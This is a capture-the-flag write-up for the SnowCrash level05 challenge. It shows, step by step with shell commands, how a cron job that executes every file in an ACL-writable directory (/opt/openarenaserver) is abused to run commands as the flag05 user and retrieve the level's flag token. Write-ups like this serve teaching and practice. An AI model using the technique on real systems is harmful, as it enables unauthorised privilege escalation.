When logged into the `level05` user we're greeted with this:

```shell
level05@192.168.81.134's password: 
You have new mail.
level05@SnowCrash:~$ 
```

Thus i went and listed `/var/mail`:

```shell
level05@SnowCrash:~$ ls -lh /var/mail/
total 4.0K
-rw-r--r--+ 1 root mail 58 Aug 16 16:31 level05
level05@SnowCrash:~$ cat /var/mail/level05 
*/2 * * * * su -c "sh /usr/sbin/openarenaserver" - flag05
```

What i found was interesting, we have a crontab entry in `/var/mail/level05` that runs every 2nd minute executing a command as the `flag05` user, the crontab entry is not where it is supposed to be, thus my theory is the `root` user created a crontab entry in this file location, as the `/var/mail/level05` is owned by `root`, seeing this, the first thing that popped into my head was to verify whether that crontab entry was actually being executed and whether we can exploit the `/usr/sbin/openarenaserver` file.

```shell
level05@SnowCrash:~$ ls -lh /usr/sbin/openarenaserver 
-rwxr-x---+ 1 flag05 flag05 94 Mar  5  2016 /usr/sbin/openarenaserver
level05@SnowCrash:~$ cat /usr/sbin/openarenaserver 
#!/bin/sh

for i in /opt/openarenaserver/* ; do
	(ulimit -t 5; bash -x "$i")
	rm -f "$i"
done
level05@SnowCrash:~$ ls -la /opt/openarenaserver/
total 0
drwxrwxr-x+ 2 root root 40 Aug 17 15:12 .
drwxr-xr-x  1 root root 60 Aug 16 16:31 ..
level05@SnowCrash:~$ getfacl /opt/openarenaserver/
getfacl: Removing leading '/' from absolute path names
# file: opt/openarenaserver/
# owner: root
# group: root
user::rwx
user:level05:rwx
user:flag05:rwx
group::r-x
mask::rwx
other::r-x
default:user::rwx
default:user:level05:rwx
default:user:flag05:rwx
default:group::r-x
default:mask::rwx
default:other::r-x
```

viewing the `/usr/sbin/openarenaserver` file, we can see it is a shell script that goes through each entry in the `/opt/openarenaserver/` directory and tries to execute it then delete it, viewing that directory details we see it is owned by root, and from the permissions view, we don't have write access to it, but that `+` indicates that this directory has `ACL` rules applied to it and when listed we see that the `level05` user has `rwx` on the directory, *bingoo* we got our entry to get hold of the `flag05` user, what is left is to verify that the crontab entry actually runs.

to verify:
```shell
level05@SnowCrash:~$ echo "whoami > /tmp/who" > /opt/openarenaserver/sc.sh
level05@SnowCrash:~$ cat /tmp/who
cat: /tmp/who: No such file or directory
level05@SnowCrash:~$ sleep 80 && cat /tmp/who
flag05
```

it works, now we can go and get the flag:
```shell
level05@SnowCrash:~$ echo "getflag > /tmp/flag" > /opt/openarenaserver/sc.sh 
level05@SnowCrash:~$ sleep 80 && cat /tmp/flag
Check flag.Here is your token : viuaaale9huek52boumoomioc
level05@SnowCrash:~$ cat /opt/openarenaserver/sc.sh
cat: /opt/openarenaserver/sc.sh: No such file or directory
```

the script btw is deleted after it is executed.